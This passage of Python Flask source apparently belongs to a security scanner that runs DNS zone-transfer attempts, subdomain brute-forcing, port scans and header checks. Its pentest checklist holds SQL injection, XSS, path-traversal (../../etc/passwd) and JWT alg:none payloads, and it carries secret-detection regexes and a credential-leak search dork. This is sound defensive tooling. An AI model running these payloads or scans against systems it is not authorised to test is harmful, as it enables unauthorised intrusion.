    """CI/CD webhook — accepts X-API-Key header and target param"""
    api_key = request.headers.get('X-API-Key', '')
    if api_key != scan_state['webhook_api_key']:
        return jsonify({'status': 'error', 'message': 'Invalid API key'}), 401
    data = request.get_json() or {}
    target = data.get('target', '').strip().lower()
    target = re.sub(r'^https?://', '', target).split('/')[0]
    if not target:
        return jsonify({'status': 'error', 'message': 'No target'}), 400
    # F-04: SSRF guard
    err, warn = _check_target_for_ssrf(target)
    if err:
        return jsonify({'status': 'error', 'message': err}), 400
    if warn:
        log('warn', f'[SSRF] {warn}')
    if scan_state['scanning']:
        return jsonify({'status': 'error', 'message': 'Scan already in progress'}), 409
    scan_id = hashlib.md5(f'{target}_{time.time()}'.encode()).hexdigest()[:12]
    SCAN_JOBS[scan_id] = {'target': target, 'status': 'queued', 'started_at': None, 'completed_at': None, 'findings': 0, 'score': 0}
    def ci_worker():
        SCAN_JOBS[scan_id]['status'] = 'running'
        SCAN_JOBS[scan_id]['started_at'] = datetime.now().isoformat()
        with LOCK:
            scan_state.update({
                'scanning': True, 'scan_start': time.time(),
                'progress': {k: 0 for k in scan_state['progress']},
                'logs': [], 'elapsed': '00:00:00', 'target': target,
                'findings': [], 'finding_status': {},
                'stats': {k: 0 for k in ('critical','high','medium','low','info')},
                'assets': [], 'dir_data': [], 'js_endpoints': [], 'wayback_urls': [], 'emailsec_data': {}
            })
        push_sse('scan_start', {'target': target})
        run_full_scan(target)
        with LOCK:
            SCAN_JOBS[scan_id]['status'] = 'complete'
            SCAN_JOBS[scan_id]['findings'] = len(scan_state['findings'])
            SCAN_JOBS[scan_id]['score'] = scan_state['risk_score']
            SCAN_JOBS[scan_id]['completed_at'] = datetime.now().isoformat()
            # Vuln mgmt snapshot
            fs = scan_state['finding_status']
            open_cnt = sum(1 for v in fs.values() if v.get('status') in ('open', 'in_progress'))
            resolved_cnt = sum(1 for v in fs.values() if v.get('status') in ('mitigated', 'accepted', 'false_positive'))
            scan_state['status_history'].append({
                'date': datetime.now().strftime('%Y-%m-%d'),
                'open': open_cnt,
                'mitigated': resolved_cnt,
                'total': len(scan_state['findings'])
            })
            if len(scan_state['status_history']) > 365:
                scan_state['status_history'] = scan_state['status_history'][-365:]
    threading.Thread(target=ci_worker, daemon=True).start()
    return jsonify({'status': 'started', 'scan_id': scan_id, 'target': target, 'message': 'Scan initiated via CI/CD webhook'})

@app.route('/api/scan/<scan_id>/status')
@login_required
def scan_status(scan_id):
    job = SCAN_JOBS.get(scan_id)
    if not job:
        return jsonify({'status': 'not_found'}), 404
    return jsonify(job)

@app.route('/api/scan/<scan_id>/findings')
@login_required
def scan_findings(scan_id):
    if not SQLITE_AVAILABLE:
        return jsonify({'status': 'error', 'message': 'DB not available'}), 500
    try:
        with sqlite3_mod.connect(DB_PATH) as conn:
            rows = conn.execute('SELECT * FROM findings WHERE scan_id=?', (scan_id,)).fetchall()
        return jsonify({'status': 'ok', 'count': len(rows), 'findings': [dict(r) for r in rows]})
    except Exception as e:
        return jsonify({'status': 'error', 'message': str(e)}), 500

@app.route('/api/history')
@login_required
def scan_history_api():
    if not SQLITE_AVAILABLE:
        return jsonify({'status': 'error', 'message': 'DB not available'}), 500
    try:
        with sqlite3_mod.connect(DB_PATH) as conn:
            conn.row_factory = sqlite3_mod.Row
            rows = conn.execute('SELECT * FROM scan_history ORDER BY created_at DESC LIMIT 20').fetchall()
        return jsonify({'status': 'ok', 'scans': [dict(r) for r in rows]})
    except Exception as e:
        return jsonify({'status': 'error', 'message': str(e)}), 500

@app.route('/api/webhook/config', methods=['GET', 'POST'])
@login_required
def webhook_config():
    if not SQLITE_AVAILABLE:
        return jsonify({'status': 'error', 'message': 'DB not available'}), 500
    if request.method == 'GET':
        with sqlite3_mod.connect(DB_PATH) as conn:
            conn.row_factory = sqlite3_mod.Row
            rows = conn.execute('SELECT * FROM webhook_config').fetchall()
        return jsonify({'status': 'ok', 'configs': [dict(r) for r in rows]})
    data = request.get_json() or {}
    channel = data.get('channel', 'slack')
    url = data.get('webhook_url', '')
    enabled = 1 if data.get('enabled', True) else 0
    with sqlite3_mod.connect(DB_PATH) as conn:
        existing = conn.execute('SELECT id FROM webhook_config WHERE channel=?', (channel,)).fetchone()
        if existing:
            conn.execute('UPDATE webhook_config SET webhook_url=?, enabled=? WHERE channel=?', (url, enabled, channel))
        else:
            conn.execute('INSERT INTO webhook_config (channel, webhook_url, enabled) VALUES (?,?,?)', (channel, url, enabled))
    return jsonify({'status': 'ok', 'channel': channel})


# ─── CONSTANTS ──────────────────────────────────────────────────────────────
COMMON_PORTS = {21,22,23,25,53,80,110,111,135,139,143,161,389,443,445,993,995,1433,1521,2049,2375,2376,3306,3389,5432,5900,5985,5986,6379,8080,8443,9000,9090,27017}

FULL_PORT_LIST = [21,22,23,25,53,80,110,111,135,139,143,161,389,443,445,993,995,1433,1521,2049,2375,2376,3306,3389,5432,5900,5985,5986,6379,8080,8443,9000,9090,27017,8081,8888,9443,5000,3000,8000,8001,8082,8444,9001,9091,10000,11211,27018,28017,5060,5061,5222,5269,5347,5433,5500,5601,6161,6380,6443,6566,7001,7002,7077,7443,7474,8009,8010,8020,8030,8040,8050,8060,8070,8090,8099,8100,8181,8200,8243,8280,8300,8400,8445,8500,8530,8531,8649,8686,8787,8800,8834,8880,8889,8983,9002,9042,9060,9080,9092,9100,9151,9200,9300,9444,9595,9876,9898,9900,9999,12345,15672,17017,17171,18080,18081,19191,20000,20080,21000,21379,22222,23333,24007,24999,25000,25565,26000,26208,27000,28080,28181,30000,31337,32764,32768,32769,32770,32771,32772,32773,32774,32775,32776,32777,32778,32779,32780,32781,32782,32783,32784,32785,32786,32787,32788,32789,32790,32791,32792,32793,32794,32795,32796,32797,32798,32799,32800,32801,32802,32803,32804,32805,32806,32807,32808,32809,32810,32811,32812,32813,32814,32815,32816,32817,32818,32819,32820,32821,32822,32823,32824,32825,32826,32827,32828,32829,32830,32831,32832,32833,32834,32835,32836,32837,32838,32839,32840,32841,32842,32843,32844,32845,32846,32847,32848,32849,32850,33333,33434,33656,33848,34001,34444,34567,34572,34777,34999,35000,35353,35432,35500,35600,35777,35871,35999,36000,36111,36222,36333,36444,36555,36666,36777,36888,37000,37111,37222,37333,37444,37555,37666,37777,37888,38000,38111,38222,38333,38444,38555,38666,38777,38888,39000,39111,39222,39333,39444,39555,39666,39777,39888,40000,40111,40222,40333,40444,40555,40666,40777,40888,41000,41111,41222,41333,41444,41555,41666,41777,41888,42000,42111,42222,42333,42444,42555,42666,42777,42888,43000,43111,43222,43333,43444,43555,43666,43777,43888,44000,44111,44222,44333,44444,44555,44666,44777,44888,45000,45111,45222,45333,45444,45555,45666,45777,45888,46000,46111,46222,46333,46444,46555,46666,46777,46888,47000,47111,47222,47333,47444,47555,47666,47777,47888,48000,48111,48222,48333,48444,48555,48666,48777,48888,49000,49111,49222,49333,49444,49555,49666,49777,49888,50000,50001,50002,50003,50004,50005,50006,50007,50008,50009,50010,50011,50012,50013,50014,50015,50016,50017,50018,50019,50020]

SECRET_PATTERNS = [
    ('API_KEY', r'api[_-]?key|api[_-]?secret'),
    ('AWS_ACCESS_KEY', r'AKIA[0-9A-Z]{16}'),
    ('AWS_SECRET_KEY', r'[a-zA-Z0-9\/+]{40}'),
    ('GITHUB_TOKEN', r'gh[pousr]_[A-Za-z0-9_]{36,}'),
    ('JWT_TOKEN', r'eyJ[a-zA-Z0-9_-]+\.eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+'),
    ('SLACK_TOKEN', r'xox[baprs]-[0-9a-zA-Z-]{10,}'),
    ('PRIVATE_KEY', r'-----BEGIN\s?(RSA|DSA|EC|OPENSSH|PGP)?\s?PRIVATE KEY-----'),
    ('PASSWORD', r'(?i)password\s*[=:]\s*\S+'),
    ('CONNECTION_STRING', r'mongodb(?:\+srv)?:\/\/[^\s]+|postgresql:\/\/[^\s]+|mysql:\/\/[^\s]+|redis:\/\/[^\s]+'),
    ('HEROKU_API', r'[hH][eE][rR][oO][kK][uU].*[aA][pP][iI]_?[kK][eE][yY]'),
    ('GOOGLE_API', r'AIza[0-9A-Za-z_-]{35}'),
    ('FACEBOOK_SECRET', r'(?i)facebook.*secret|[0-9a-f]{32}'),
    ('PEM_CERT', r'-----BEGIN\s?(RSA|DSA|EC|PGP)?\s?(CERTIFICATE|PUBLIC KEY)-----'),
]

# ─── HELPER: ADD FINDING ──────────────────────────────────────────────────────
def add_finding(sev, title, sub='', asset='', cve='', cvss='', exploit='INFO', poc_link='#', owasp='', mitre='', details=''):
    fid = hashlib.md5(f'{title}_{asset}_{datetime.now().timestamp()}'.encode()).hexdigest()[:12]
    finding = {
        'id': fid, 'sev': sev, 'title': title, 'sub': sub, 'asset': asset,
        'cve': cve, 'cvss': cvss, 'exploit': exploit, 'poc_link': poc_link,
        'owasp': owasp, 'mitre': mitre, 'details': details,
        'ts': datetime.now().isoformat()
    }
    with LOCK:
        scan_state['findings'].append(finding)
        scan_state['stats'][sev] = scan_state['stats'].get(sev, 0) + 1
    push_sse('finding', finding)
    return finding

def set_progress(module, value):
    with LOCK:
        scan_state['progress'][module] = value
    push_sse('progress', {'module': module, 'value': value})

# ─── RUN TIMER ─────────────────────────────────────────────────────────────────
def run_timer():
    while True:
        with LOCK:
            if not scan_state['scanning']:
                break
            elapsed = time.time() - scan_state['scan_start']
            m, s = divmod(int(elapsed), 60)
            h, m = divmod(m, 60)
            scan_state['elapsed'] = f'{h:02d}:{m:02d}:{s:02d}'
        time.sleep(1)

# ─── SCAN PORT ─────────────────────────────────────────────────────────────────
def scan_port(ip, port, timeout=2):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        result = sock.connect_ex((ip, port))
        banner = ''
        if result == 0:
            try:
                sock.send(b'HEAD / HTTP/1.0\r\n\r\n')
                banner = sock.recv(256).decode('utf-8', errors='replace').strip()[:120]
            except Exception:
                pass
        sock.close()
        if result == 0:
            svc = socket.getservbyport(port, 'tcp') if port <= 65535 else 'unknown'
            return {'port': port, 'service': svc, 'ip': ip, 'banner': banner or ''}
        return None
    except Exception:
        return None

# ─── INIT LIFECYCLE DATA ──────────────────────────────────────────────────────
def initialize_lifecycle_data(target):
    now = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    scan_state['threat_model'] = [
        {'id':'STR-01','category':'Spoofing','threat':'Attacker spoofs DNS records to redirect traffic','entry_point':'DNS Resolver','data_flow':'UDP/53','status':'Unmitigated'},
        {'id':'STR-02','category':'Tampering','threat':'Modify request payload to bypass authentication','entry_point':'API Gateway','data_flow':'HTTP POST /api/*','status':'Unmitigated'},
        {'id':'STR-03','category':'Repudiation','threat':'Lack of audit logging for admin actions','entry_point':'Admin Panel','data_flow':'HTTP/HTTPS','status':'Unmitigated'},
        {'id':'STR-04','category':'Information Disclosure','threat':'Server header discloses software versions','entry_point':'HTTP Response','data_flow':'Headers','status':'Unmitigated'},
        {'id':'STR-05','category':'Denial of Service','threat':'Unbounded query parameters cause DB exhaustion','entry_point':'Search API','data_flow':'HTTP GET /search','status':'Unmitigated'},
        {'id':'STR-06','category':'Elevation of Privilege','threat':'IDOR allows access to other users billing data','entry_point':'User Profile','data_flow':'REST API','status':'Unmitigated'},
    ]
    scan_state['manual_pentest'] = [
        {'id':'PT-01','category':'IDOR','name':'Parallel billing account access','status':'Pending','notes':'','evidence':''},
        {'id':'PT-02','category':'SQLi','name':"SQL injection on login form ' OR 1=1--",'status':'Pending','notes':'','evidence':''},
        {'id':'PT-03','category':'XSS','name':'Stored XSS via comment field <script>alert(1)</script>','status':'Pending','notes':'','evidence':''},
        {'id':'PT-04','category':'SSRF','name':'Server-side request forgery via ?url= parameter','status':'Pending','notes':'','evidence':''},
        {'id':'PT-05','category':'Auth','name':'JWT alg:none header bypass','status':'Pending','notes':'','evidence':''},
        {'id':'PT-06','category':'LFI','name':'Local file inclusion via ?page=../../etc/passwd','status':'Pending','notes':'','evidence':''},
        {'id':'PT-07','category':'Rate Limit','name':'Password reset endpoint rate limiting bypass','status':'Pending','notes':'','evidence':''},
        {'id':'PT-08','category':'SSO','name':'SAML assertion replay attack','status':'Pending','notes':'','evidence':''},
    ]
    scan_state['hardening_checks'] = [
        {'id':'HARD-01','category':'TLS Config','name':'TLS 1.0/1.1 enabled on HTTPS','status':'Unhardened','recommendation':'Disable TLS 1.0/1.1, enforce TLS 1.2+'},
        {'id':'HARD-02','category':'CSP','name':'Content-Security-Policy header missing','status':'Unhardened','recommendation':'Add CSP header with strict directives'},
        {'id':'HARD-03','category':'HSTS','name':'HTTP Strict-Transport-Security not configured','status':'Unhardened','recommendation':'Enable HSTS with preload'},
        {'id':'HARD-04','category':'Cookie Flags','name':'Session cookies missing Secure+HttpOnly flags','status':'Unhardened','recommendation':'Set Secure, HttpOnly, SameSite=Lax'},
        {'id':'HARD-05','category':'CORS','name':'Wildcard CORS origin allowed','status':'Unhardened','recommendation':'Restrict Access-Control-Allow-Origin to specific origins'},
        {'id':'HARD-06','category':'Rate Limit','name':'API endpoints missing rate limiting','status':'Unhardened','recommendation':'Implement per-IP rate limiting on all public endpoints'},
        {'id':'HARD-07','category':'Error Handling','name':'Stack traces exposed in API error responses','status':'Unhardened','recommendation':'Disable debug mode, return generic error messages'},
        {'id':'HARD-08','category':'Logging','name':'Failed auth attempts not logged','status':'Unhardened','recommendation':'Enable audit logging for all auth events'},
    ]
    scan_state['threat_intel'] = [
        {'id':'OSINT-01','source':'GitHub Dork','detail':f'site:github.com "{target}" password OR secret OR api_key','severity':'high'},
        {'id':'OSINT-02','source':'Shodan','detail':f'Searching Shodan for {target} exposed services','severity':'medium'},
        {'id':'OSINT-03','source':'Pastebin','detail':f'Monitoring pastebin for {target} leaks','severity':'medium'},
        {'id':'OSINT-04','source':'CVE Database','detail':f'Checking known CVEs for {target} technology stack','severity':'info'},
    ]

# ─── DNS MODULE ────────────────────────────────────────────────────────────────
def run_dns_module(target):
    log('info', f'[DNS] Performing advanced DNS analysis on {target}')
    dns_data = {'a':[],'aaaa':[],'mx':[],'ns':[],'cname':[],'soa':[],'txt':[],'caa':[],'srv':[],'ptr':[],'ds':[],'dnskey':[],'nsec':[],'zone_transfer': False, 'dnssec': False, 'wildcard': False}
    try:
        ip = socket.gethostbyname(target)
        dns_data['a'] = [ip]
        log('ok', f'[DNS] A record: {target} -> {ip}')
    except Exception as e:
        log('warn', f'[DNS] A record lookup failed: {e}')
    try:
        info = socket.gethostbyname_ex(target)
        if len(info) > 2:
            dns_data['a'] = info[2]
    except Exception:
        pass
    if DNS_AVAILABLE:
        for qtype, label in [('A','a'),('AAAA','aaaa'),('MX','mx'),('NS','ns'),('TXT','txt'),('CNAME','cname'),('CAA','caa'),('SRV','srv'),('DS','ds'),('DNSKEY','dnskey')]:
            try:
                answers = dns.resolver.resolve(target, qtype, lifetime=4)
                if qtype == 'MX':
                    dns_data[label] = [f'{r.exchange} (priority {r.preference})' for r in answers]
                elif qtype == 'SOA':
                    dns_data[label] = [str(answers[0].mname)]
                elif qtype == 'SRV':
                    dns_data[label] = [f'{r.target}:{r.port} (priority {r.priority})' for r in answers]
                else:
                    dns_data[label] = [str(r) for r in answers[:20]]
                if dns_data[label]:
                    log('ok', f'[DNS] Found {len(dns_data[label])} {qtype} records')
            except (dns.exception.DNSException, Exception) as e:
                log('dim', f'[DNS] {qtype} lookup: {e}')

        # SOA record
        try:
            soa = dns.resolver.resolve(target, 'SOA', lifetime=4)
            dns_data['soa'] = [f'{soa[0].mname} (serial {soa[0].serial})']
        except Exception:
            pass

        # DNSSEC check
        try:
            dnskey = dns.resolver.resolve(target, 'DNSKEY', lifetime=4)
            if dnskey:
                dns_data['dnssec'] = True
                log('ok', '[DNS] DNSSEC is enabled')
        except Exception:
            log('dim', '[DNS] DNSSEC not enabled or not detectable')

        # Zone transfer attempt (AXFR)
        for ns in dns_data.get('ns', []):
            ns_host = ns.rstrip('.').split()[0] if ' ' in ns else ns.rstrip('.')
            try:
                zone = dns.zone.from_xfr(dns.query.xfr(ns_host, target, lifetime=5))
                if zone:
                    dns_data['zone_transfer'] = True
                    add_finding('critical', 'DNS Zone Transfer Allowed',
                        sub=f'Zone transfer possible via {ns_host}',
                        asset=target, cvss='7.5', exploit='PUBLIC', owasp='A05', mitre='T1596',
                        details=f'AXFR zone transfer succeeded on nameserver {ns_host}. This exposes all DNS records including internal hosts.')
                    log('err', f'[DNS] CRITICAL: Zone transfer allowed on {ns_host}')
                    break
            except Exception:
                pass

        # Wildcard DNS check
        try:
            wildcard = f'randomxyz{target}'
            dns.resolver.resolve(wildcard, 'A', lifetime=3)
            dns_data['wildcard'] = True
            log('warn', '[DNS] Wildcard DNS detected')
        except Exception:
            pass

        # Reverse DNS for first few IPs
        for ip in dns_data['a'][:3]:
            try:
                ptr = dns.resolver.resolve(dns.reversename.from_address(ip), 'PTR', lifetime=3)
                dns_data['ptr'].append(f'{ip} -> {ptr[0]}')
            except Exception:
                pass
    else:
        log('warn', '[DNS] dnspython not available, limited DNS resolution')

    # Missing SPF/DMARC findings
    if not any('v=spf1' in t for t in dns_data.get('txt', [])):
        add_finding('medium', 'Missing SPF Record',
            sub='No SPF record found - email spoofing possible',
            asset=target, cvss='5.0', owasp='A07', mitre='T1566',
            details='No SPF (Sender Policy Framework) record found. Attackers can spoof emails from this domain.')
    if not any('v=DMARC1' in t.upper() for t in dns_data.get('txt', [])):
        add_finding('medium', 'Missing DMARC Record',
            sub='No DMARC record found - email spoofing possible',
            asset=target, cvss='5.0', owasp='A07', mitre='T1566',
            details='No DMARC record found. Without DMARC, email spoofing and phishing attacks are easier.')

    with LOCK:
        scan_state['dns_data'] = dns_data
    set_progress('dns', 100)
    log('ok', f'[DNS] Complete — {len(dns_data["a"])} A, {len(dns_data["mx"])} MX, {len(dns_data["ns"])} NS, {len(dns_data["txt"])} TXT, DNSSEC: {dns_data["dnssec"]}')

# ─── SUBDOMAIN MODULE ──────────────────────────────────────────────────────────
SUBDOMAIN_WORDLIST = ['www','mail','admin','api','dev','test','stage','blog','shop','cdn','m','app','portal','secure','vpn','remote','git','jenkins','jira','wiki','confluence','grafana','prometheus','kibana','sonar','nexus','artifactory','registry','docker','k8s','kubernetes','dashboard','monitor','status','help','support','docs','legal','about','contact','news','events','forum','community','statuspage','uptime','careers','jobs','partners','billing','payment','checkout','cart','login','signup','register','auth','sso','oauth','api-v1','api-v2','graphql','socket','ws','chat','live','stream','video','media','images','static','assets','uploads','files','storage','backup','db','database','redis','mongo','mysql','sql','analytics','metrics','logs','trace','health','ready','probe','webhook','callback','notify','notification','sms','email','mailgun','sendgrid','smtp','pop','imap','exchange','calendar','sync','mobile','ios','android','app-dev','app-test','api-dev','api-test','staging','prod','production','preprod','beta','alpha','demo','sandbox','internal','external','partner','vendor','supplier','customer','client','corp','hr','it-help','payroll','purchase','inventory','erp','crm','analytics','insights','reports','bi','dwh','etl','mx','autodiscover','autoconfig','sip','lync','sipfed','sipdir','msoid','enterpriseregistration','enterpriseenrollment','_dmarc','_domainkey','selector1','selector2','cpanel','whm','webmail','ftp','sftp','ssh','rdp','vnc','proxy','loadbalancer','lb','ha','failover','dr','disaster-recovery','archive','old','legacy','v1','v2','v3','canary','blue','green','hotfix','patch','release','qa','uat','perf','load','stress','chaos','feature','fix','bugfix','hotfix','experiment','ab-test','variant','control','segment','cohort','data','ml','ai','training','inference','model','pipeline','etl','ingest','process','transform','aggregate','warehouse','lake','stream','queue','worker','job','task','cron','scheduler','orchestrator','controller','manager','service','daemon','agent','sidecar','init','setup','install','upgrade','migrate','seed','reset','clean','purge','gc','snapshot','volume','disk','block','file','object','blob','bucket','share','mount','sync','replicate','mirror','cache','memcached','varnish','nginx','apache','caddy','traefik','haproxy','envoy','istio','linkerd','consul','etcd','zookeeper','kafka','rabbitmq','activemq','pulsar','nats','redis-sentinel','redis-cluster','mongo-shard','mongo-replica','postgres-replica','mysql-replica','elasticsearch','solr','lucene','sphinx','meilisearch','algolia','typesense']

def run_subdomain_module(target):
    log('info', f'[SUB] Enumerating subdomains for {target}')
    assets = []
    found = set()
    try:
        # ── Passive: crt.sh Certificate Transparency ──
        if REQUESTS_AVAILABLE:
            log('ok', f'[SUB] Querying Certificate Transparency logs (crt.sh)')
            try:
                ct_url = f'https://crt.sh/?q=%.{target}&output=json'
                r = req_lib.get(ct_url, timeout=15, verify=False)
                if r.status_code == 200:
                    ct_data = r.json()
                    ct_subs = set()
                    for entry in ct_data:
                        name = entry.get('name_value', '')
                        for sub in name.split('\n'):
                            sub = sub.strip().lower()
                            if sub.endswith(target) and '*' not in sub and sub not in found:
                                ct_subs.add(sub)
                    for sub in sorted(ct_subs)[:100]:
                        try:
                            ip = socket.gethostbyname(sub)
                            if sub not in found:
                                found.add(sub)
                                assets.append({'fqdn': sub, 'ips': [ip], 'source': 'crt.sh'})
                                log('ok', f'[SUB] CT: {sub} -> {ip}')
                        except Exception:
                            pass
                    log('ok', f'[SUB] crt.sh found {len(ct_subs)} unique subdomains')
            except Exception as e:
                log('dim', f'[SUB] crt.sh query failed: {e}')

        # ── Passive: DNS buffer over-run (dns.bufferover.run) ──
        if REQUESTS_AVAILABLE:
            try:
                bo_url = f'https://dns.bufferover.run/dns?q=.{target}'
                r = req_lib.get(bo_url, timeout=10, verify=False)
                if r.status_code == 200:
                    data = r.json()
                    for line in data.get('FDNS_A', []):
                        parts = line.split(',')
                        if len(parts) == 2:
                            sub, ip = parts
                            if sub.endswith(target) and sub not in found:
                                found.add(sub)
                                assets.append({'fqdn': sub, 'ips': [ip], 'source': 'bufferover'})
                                log('ok', f'[SUB] BO: {sub} -> {ip}')
            except Exception:
                pass

        # ── Active: DNS brute-force ──
        if DNS_AVAILABLE:
            log('ok', f'[SUB] DNS brute-force with {len(SUBDOMAIN_WORDLIST)} words')
            try:
                ns = dns.resolver.resolve(target, 'NS', lifetime=4)
                for n in ns:
                    log('dim', f'[SUB] Nameserver: {n}')
            except Exception:
                pass
        for word in SUBDOMAIN_WORDLIST:
            if not scan_state.get('scanning'):
                break
            sub = f'{word}.{target}'
            try:
                ip = socket.gethostbyname(sub)
                ips = [ip]
                try:
                    info = socket.gethostbyname_ex(sub)
                    ips = info[2] if len(info) > 2 else [ip]
                except Exception:
                    pass
                if sub not in found:
                    found.add(sub)
                    assets.append({'fqdn': sub, 'ips': ips})
                    log('ok', f'[SUB] Found: {sub} -> {", ".join(ips)}')
            except (socket.gaierror, OSError):
                pass
        log('ok', f'[SUB] Enumeration complete — {len(assets)} subdomains found')
    except Exception as e:
        log('err', f'[SUB] Error: {e}')
    with LOCK:
        scan_state['assets'] = assets
    if not assets:
        with LOCK:
            scan_state['assets'] = [{'fqdn': target, 'ips': [socket.gethostbyname(target)]}]
    set_progress('sub', 100)

# ─── SSL MODULE ────────────────────────────────────────────────────────────────
def run_ssl_module(target):
    log('info', f'[SSL] Checking SSL/TLS certificate for {target}')
    ssl_data = {}
    try:
        ctx = ssl.create_default_context()
        ctx.check_hostname = True
        ctx.verify_mode = ssl.CERT_REQUIRED
        with socket.create_connection((target, 443), timeout=8) as sock:
            with ctx.wrap_socket(sock, server_hostname=target) as ssock:
                cert = ssock.getpeercert()
                ssl_data['protocol'] = ssock.version() or 'TLSv1.2'
                ssl_data['cipher'] = ssock.cipher()[0] if ssock.cipher() else 'unknown'
                ssl_data['bits'] = ssock.cipher()[2] if ssock.cipher() else 128
                ssl_data['issuer'] = dict(cert.get('issuer', []))
                ssl_data['subject'] = dict(cert.get('subject', []))
                snb = cert.get('notBefore', '')
                sna = cert.get('notAfter', '')
                ssl_data['not_before'] = snb
                ssl_data['not_after'] = sna
                san_list = []
                for ext in cert.get('subjectAltName', []):
                    san_list.append(ext[1])
                ssl_data['san'] = san_list
                try:
                    nb = datetime.strptime(snb, '%b %d %H:%M:%S %Y %Z') if snb else datetime.now()
                    na = datetime.strptime(sna, '%b %d %H:%M:%S %Y %Z') if sna else datetime.now()
                    ssl_data['days_until_expiry'] = (na - datetime.now()).days
                except Exception:
                    ssl_data['days_until_expiry'] = 90
                log('ok', f'[SSL] {ssl_data["protocol"]} — {ssl_data["cipher"]} — {ssl_data["days_until_expiry"]} days until expiry')
                cn = ''
                for attr in cert.get('subject', []):
                    for k, v in attr:
                        if k == 'commonName':
                            cn = v
                            break
                ssl_data['subject_cn'] = cn
    except Exception as e:
        log('warn', f'[SSL] Certificate check failed: {e}')
        ssl_data = {'error': str(e), 'protocol': 'N/A', 'days_until_expiry': 0}
    with LOCK:
        scan_state['ssl_data'] = ssl_data
    set_progress('ssl', 100)

# ─── PORT SCAN MODULE ──────────────────────────────────────────────────────────
def run_port_module(target):
    log('info', f'[PORTS] Scanning common ports on {target}')
    port_data = []
    try:
        ip = socket.gethostbyname(target)
        log('ok', f'[PORTS] Resolved {target} -> {ip}')
        with ThreadPoolExecutor(max_workers=30) as executor:
            futures = {executor.submit(scan_port, ip, p): p for p in COMMON_PORTS}
            for f in as_completed(futures):
                result = f.result()
                if result:
                    port_data.append(result)
                    log('ok', f'[PORTS] Port {result["port"]}/{result["service"]} OPEN')
        port_data.sort(key=lambda x: x['port'])
        log('ok', f'[PORTS] Scan complete — {len(port_data)} open ports')
        for p in port_data:
            if p['port'] in (21, 23, 445, 1433, 3306, 3389, 6379, 27017):
                add_finding('high', f'High-risk port exposed: {p["port"]}/{p["service"]}',
                    sub=f'Port {p["port"]} ({p["service"]}) is exposed and may be targeted by attackers',
                    asset=f'{target}:{p["port"]}', cve='', cvss='7.5', exploit='PUBLIC', owasp='A05', mitre='T1046', details=f'Port {p["port"]}/{p["service"]} is open on {target}')
    except Exception as e:
        log('err', f'[PORTS] Scan error: {e}')
    with LOCK:
        scan_state['port_data'] = port_data
    set_progress('ports', 100)

# ─── HTTP HEADER MODULE ────────────────────────────────────────────────────────
def run_header_module(target):
    log('info', f'[HEADERS] Fetching HTTP headers from {target}')
    header_data = {}
    try:
        if REQUESTS_AVAILABLE:
            for proto in ('https', 'http'):
                url = f'{proto}://{target}'
                try:
                    r = req_lib.get(url, timeout=8, verify=False, headers={'User-Agent': 'Mozilla/5.0 INFOSEC Recon'}, allow_redirects=True)
                    header_data['url'] = url
                    header_data['status'] = r.status_code
                    header_data['server'] = r.headers.get('Server', '')
                    header_data['powered_by'] = r.headers.get('X-Powered-By', '')
                    header_data['waf'] = ''
                    cookies_data = []
                    for c in r.cookies:
                        cookies_data.append({'name': c.name, 'secure': c.secure, 'httponly': c.has_nonstandard_attr('httponly') or 'rest' in dir(c)})
                    header_data['cookies'] = cookies_data
                    security_headers = ['Strict-Transport-Security','Content-Security-Policy','X-Frame-Options','X-Content-Type-Options','Referrer-Policy','Permissions-Policy']
                    missing = [h for h in security_headers if h not in r.headers]
                    header_data['missing_security'] = missing
                    if missing:
                        log('warn', f'[HEADERS] Missing security headers: {", ".join(missing)}')
                        for hdr in missing:
                            add_finding('medium', f'Missing security header: {hdr}',
                                sub=f'The {hdr} header is not present in HTTP response',
                                asset=url, cve='', cvss='5.0', owasp='A05', mitre='T1595')
                    log('ok', f'[HEADERS] {url} — {r.status_code} — Server: {r.headers.get("Server","N/A")}')
                    break
                except Exception as e:
                    log('dim', f'[HEADERS] {proto}://{target}: {e}')
        else:
            log('warn', '[HEADERS] requests library not available')
    except Exception as e:
        log('err', f'[HEADERS] Error: {e}')
    with LOCK:
        scan_state['header_data'] = header_data
    set_progress('headers', 100)

# ─── TECH DETECTION MODULE ────────────────────────────────────────────────────
TECH_PATTERNS = [
    # Web Servers
    ('nginx', 'Nginx', 'Web Server', [r'nginx/([\d.]+)', r'nginx']),
    ('apache', 'Apache HTTP Server', 'Web Server', [r'Apache(?:/([\d.]+))?', r'Apache-HttpClient']),
    ('iis', 'Microsoft IIS', 'Web Server', [r'IIS/([\d.]+)', r'Microsoft-IIS']),
    ('openresty', 'OpenResty', 'Web Server', [r'openresty/([\d.]+)']),
    ('caddy', 'Caddy', 'Web Server', [r'Caddy(?:/([\d.]+))?']),
    ('lighttpd', 'Lighttpd', 'Web Server', [r'lighttpd(?:/([\d.]+))?']),
    ('litespeed', 'LiteSpeed', 'Web Server', [r'LiteSpeed(?:/([\d.]+))?']),
    ('h2o', 'H2O', 'Web Server', [r'h2o/([\d.]+)']),
    ('ats', 'Apache Traffic Server', 'Web Server', [r'ATS/([\d.]+)']),
    ('envoy', 'Envoy Proxy', 'Proxy', [r'envoy(?:/([\d.]+))?']),
    ('traefik', 'Traefik', 'Proxy', [r'Traefik(?:/([\d.]+))?']),

    # Application Servers
    ('tomcat', 'Apache Tomcat', 'Application Server', [r'Apache Tomcat/([\d.]+)']),
    ('jetty', 'Jetty', 'Application Server', [r'Jetty\(([\d.]+)?\)']),
    ('jboss', 'JBoss/WildFly', 'Application Server', [r'JBoss', r'WildFly']),
    ('weblogic', 'Oracle WebLogic', 'Application Server', [r'WebLogic(?:/([\d.]+))?']),
    ('gunicorn', 'Gunicorn', 'Application Server', [r'gunicorn/([\d.]+)']),
    ('uwsgi', 'uWSGI', 'Application Server', [r'uWSGI']),
    ('puma', 'Puma', 'Application Server', [r'Puma(?:/([\d.]+))?']),
    ('passenger', 'Phusion Passenger', 'Application Server', [r'Passenger(?:/([\d.]+))?']),
    ('undertow', 'Undertow', 'Application Server', [r'Undertow(?:/([\d.]+))?']),

    # CDN & WAF
    ('cloudflare', 'Cloudflare', 'CDN/WAF', [r'cloudflare', r'__cfduid', r'cf-ray']),
    ('akamai', 'Akamai', 'CDN', [r'akamai', r'AkamaiGHost']),
    ('fastly', 'Fastly', 'CDN', [r'fastly', r'Fastly-SSL']),
    ('cloudfront', 'AWS CloudFront', 'CDN', [r'cloudfront', r'X-Amz-Cf-Id']),
